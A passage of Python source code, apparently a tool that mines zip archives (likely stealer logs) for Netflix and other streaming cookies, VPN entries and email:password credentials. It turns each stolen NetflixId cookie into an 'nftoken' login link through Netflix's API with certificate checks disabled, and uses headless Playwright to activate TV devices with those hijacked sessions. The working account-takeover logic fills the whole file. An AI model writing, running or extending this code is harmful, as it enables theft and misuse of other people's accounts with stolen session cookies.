                    "info": bucket["info"] or current_info,
                    "url": bucket["url"],
                    "source": src_label,
                }
            )

    if len(entries) < limit:
        for vpn_entry in identify_vpn_entries(text, limit=limit - len(entries), source_name=source_name):
            uid = f"{vpn_entry['service']}:{vpn_entry['cookie']}"
            if uid not in seen_keys:
                seen_keys.add(uid)
                vpn_entry.setdefault("source", src_label)
                entries.append(vpn_entry)

    return entries[:limit]


def identify_streaming_entries_from_zip(zip_source, limit=MAX_COOKIES, _depth=0, archive_name=""):
    if _depth > 2:
        return []

    found = []
    seen = set()
    total_read = 0
    src = io.BytesIO(zip_source) if isinstance(zip_source, (bytes, bytearray)) else zip_source

    with zipfile.ZipFile(src, "r") as zf:
        for info in zf.infolist():
            if len(found) >= limit or total_read >= MAX_ZIP_TOTAL_BYTES:
                break
            if _should_skip_zip_entry(info):
                continue
            try:
                raw_bytes = zf.read(info)
            except Exception:
                continue

            total_read += len(raw_bytes)
            inner_name = f"{archive_name}/{info.filename}" if archive_name else info.filename
            if info.filename.lower().endswith(".zip") or raw_bytes.startswith(b"PK\x03\x04"):
                try:
                    for entry in identify_streaming_entries_from_zip(
                        raw_bytes, limit=limit - len(found), _depth=_depth + 1, archive_name=inner_name
                    ):
                        uid = f"{entry['service']}:{entry['cookie']}"
                        if uid not in seen:
                            seen.add(uid)
                            found.append(entry)
                except zipfile.BadZipFile:
                    pass
                continue

            if b"\x00" in raw_bytes[:4096]:
                continue

            text = raw_bytes.decode("utf-8", errors="ignore")
            has_cookie_key = any(k in text for k in _ALL_STREAMING_KEYS)
            has_netscape_or_json = ("\t" in text or '"domain"' in text or "TRUE/" in text or "FALSE/" in text)
            has_cred = ("@" in text and (":" in text or "password" in text.lower() or "pass" in text.lower()))
            if not has_cookie_key and not has_netscape_or_json and not has_cred:
                continue

            for entry in identify_streaming_entries(text, limit=limit - len(found), source_name=inner_name):
                uid = f"{entry['service']}:{entry['cookie']}"
                if uid not in seen:
                    seen.add(uid)
                    found.append(entry)
                    if len(found) >= limit:
                        break

    return found[:limit]


def extract_cookie_entries_from_zip(zip_source, limit=MAX_COOKIES, _depth=0):
    if _depth > 2:
        return []

    found = []
    seen = {}
    total_read = 0

    src = io.BytesIO(zip_source) if isinstance(zip_source, (bytes, bytearray)) else zip_source

    with zipfile.ZipFile(src, "r") as zf:
        for info in zf.infolist():
            if len(found) >= limit or total_read >= MAX_ZIP_TOTAL_BYTES:
                break
            if _should_skip_zip_entry(info):
                continue

            try:
                raw_bytes = zf.read(info)
            except Exception:
                continue

            total_read += len(raw_bytes)
            name_lower = info.filename.lower()

            if name_lower.endswith(".zip") or raw_bytes.startswith(b"PK\x03\x04"):
                try:
                    nested = extract_cookie_entries_from_zip(
                        raw_bytes, limit=limit - len(found), _depth=_depth + 1
                    )
                    for entry in nested:
                        tok = entry["cookie"]
                        if tok not in seen:
                            seen[tok] = entry
                            found.append(entry)
                except zipfile.BadZipFile:
                    pass
                continue

            # Skip binary files before decoding.
            if b"\x00" in raw_bytes[:4096]:
                continue

            text = raw_bytes.decode("utf-8", errors="ignore")
            if REQUIRED_COOKIE not in text:
                continue

            for entry in extract_cookie_entries(text, limit=limit - len(found)):
                tok = entry["cookie"]
                if tok not in seen:
                    seen[tok] = entry
                    found.append(entry)
                    if len(found) >= limit:
                        break
                elif entry["info"]:
                    for k, v in entry["info"].items():
                        seen[tok]["info"].setdefault(k, v)

    return found[:limit]


def extract_cookies_from_zip(zip_source, limit=MAX_COOKIES, _depth=0):
    return [
        entry["cookie"]
        for entry in extract_cookie_entries_from_zip(zip_source, limit=limit, _depth=_depth)
    ]


def build_nftoken_link(token):
    return f"https://netflix.com/?nftoken={token}"


def build_tv_nftoken_link(token):
    return f"https://www.netflix.com/tv2?nftoken={token}"


_TV_QUEUE = queue.Queue()
_TV_WORKER_STARTED = False
_TV_WORKER_LOCK = threading.Lock()


def _launch_playwright_browser(p):
    for launch_kwargs in (
        {"headless": True},
        {"headless": True, "channel": "msedge"},
        {"headless": True, "channel": "chrome"},
    ):
        try:
            return p.chromium.launch(**launch_kwargs)
        except Exception:
            continue
    raise RuntimeError("No Chromium/Edge/Chrome browser available for Playwright.")


def _run_tv_job(browser, token, clean_code):
    login_url = build_nftoken_link(token)
    tv_url = "https://www.netflix.com/tv2"

    context = browser.new_context(
        user_agent=(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
        ),
        locale="en-US",
    )
    try:
        # Block heavy static assets so nftoken + /tv2 resolve in minimal time.
        context.route(
            "**/*",
            lambda route: route.abort()
            if route.request.resource_type in ("image", "media", "font")
            else route.continue_(),
        )
        page = context.new_page()

        page.goto(login_url, wait_until="domcontentloaded", timeout=20000)
        try:
            page.wait_for_function("() => !window.location.search.includes('nftoken=')", timeout=10000)
        except Exception:
            pass

        page.goto(tv_url, wait_until="domcontentloaded", timeout=20000)
        if "/login" in page.url.lower():
            raise RuntimeError(f"nftoken did not establish session (landed on {page.url}).")

        for banner_sel in ("#onetrust-accept-btn-handler", "button:has-text('Accept')"):
            try:
                btn = page.locator(banner_sel)
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    break
            except Exception:
                pass

        code_selector = (
            "input[data-uia*='code']:visible, input[data-uia*='pin']:visible, "
            "input[name*='code']:visible, input[name*='pin']:visible, "
            "input[type='text']:visible, input[type='tel']:visible, "
            "input[type='number']:visible, input:not([type]):visible"
        )
        page.wait_for_selector(code_selector, timeout=15000)

        inputs = page.locator(code_selector)
        count = inputs.count()
        if count == 0:
            raise RuntimeError(f"No code input found on {page.url}.")

        if count >= len(clean_code):
            for idx, ch in enumerate(clean_code):
                inputs.nth(idx).fill(ch)
        else:
            inputs.first.click()
            inputs.first.fill(clean_code)

        submit_btn = page.locator(
            "button[type='submit']:visible, button[data-uia*='submit']:visible, "
            "button[data-uia*='continue']:visible, button:has-text('Continue'):visible"
        )
        if submit_btn.count() > 0:
            submit_btn.first.click()
        else:
            page.keyboard.press("Enter")

        try:
            page.wait_for_load_state("networkidle", timeout=3500)
        except Exception:
            page.wait_for_timeout(1200)

        body_text = (page.locator("body").inner_text(timeout=3000) or "").strip()
        return page.url, " ".join(body_text.split())[:180]
    finally:
        context.close()


def _tv_worker_loop():
    from playwright.sync_api import sync_playwright

    with sync_playwright() as p:
        browser = _launch_playwright_browser(p)
        try:
            while True:
                token, clean_code, result_q = _TV_QUEUE.get()
                try:
                    if not browser.is_connected():
                        browser = _launch_playwright_browser(p)
                    res = _run_tv_job(browser, token, clean_code)
                    result_q.put((True, res))
                except Exception as exc:
                    result_q.put((False, exc))
                finally:
                    _TV_QUEUE.task_done()
        finally:
            try:
                browser.close()
            except Exception:
                pass


def _ensure_tv_worker():
    global _TV_WORKER_STARTED
    with _TV_WORKER_LOCK:
        if not _TV_WORKER_STARTED:
            threading.Thread(target=_tv_worker_loop, daemon=True).start()
            _TV_WORKER_STARTED = True


def activate_tv_with_nftoken(token, code):
    clean_code = re.sub(r"[\s\-]+", "", str(code).strip())
    if not re.fullmatch(r"\d{6,8}", clean_code):
        raise ValueError("TV code must be 6 to 8 digits.")

    _ensure_tv_worker()
    result_q = queue.Queue(maxsize=1)
    _TV_QUEUE.put((token, clean_code, result_q))
    ok, payload = result_q.get(timeout=45)
    if not ok:
        raise payload
    return payload


def fetch_nftoken(netflix_id, session=None):
    if not netflix_id or netflix_id == "...":
        raise ValueError("Missing or placeholder NetflixId.")

    headers = dict(BASE_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"

    client = session or requests
    response = client.get(
        API_URL,
        params=QUERY_PARAMS,
        headers=headers,
        timeout=30,
        verify=False,
    )
    response.raise_for_status()

    data = response.json()
    token_data = (
        (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
        or {}
    )
    token = token_data.get("token")
    expires = token_data.get("expires")

    if not token:
        detail = data.get("error") or data.get("message") or json.dumps(data)[:300]
        raise ValueError(f"No token found in response ({detail})")

    # Normalize 13-digit millisecond timestamps to seconds.
    if isinstance(expires, int) and len(str(expires)) == 13:
        expires //= 1000

    return token, expires


def format_expiry(expires):
    if not isinstance(expires, (int, float)):
        return "Unknown"
    try:
        return datetime.fromtimestamp(expires).strftime("%Y-%m-%d %H:%M:%S")
    except Exception:
        return str(expires)


def main():
    raw_cookie = get_raw_cookie()
    if raw_cookie is None:
        print(f"No cookie provided and {INPUT_FILE} has no valid cookie.")
        return

    kind, payload = _resolve_cookie_source(raw_cookie)
    if kind == "zip":
        try:
            cookies = extract_cookies_from_zip(payload, limit=MAX_COOKIES)
        except Exception as exc:
            print(f"Failed to read zip: {exc}")
            return
    else:
        cookies = extract_cookie_list(payload, limit=MAX_COOKIES)

    if not cookies:
        print("No valid NetflixId cookie found in input.")
        return

    total = len(cookies)
    print(f"Fetching {total} token(s)...", flush=True)

    succeeded = 0
    failed = 0

    with requests.Session() as session, open(OUTPUT_FILE, "w", encoding="utf-8") as out_file:
        for idx, netflix_id in enumerate(cookies, start=1):
            try:
                token, expires = fetch_nftoken(netflix_id, session=session)
            except (requests.RequestException, ValueError):
                failed += 1
            else:
                succeeded += 1
                out_file.write(f"Login URL : {build_nftoken_link(token)}\n")
                out_file.write(f"Expires   : {format_expiry(expires)}\n\n")
                out_file.flush()

            if idx % 25 == 0 or idx == total:
                print(f"Progress: {idx}/{total} (ok: {succeeded}, failed: {failed})", flush=True)

    print(f"Saved {succeeded} token(s) to {OUTPUT_FILE}.")


if __name__ == "__main__":
    main()
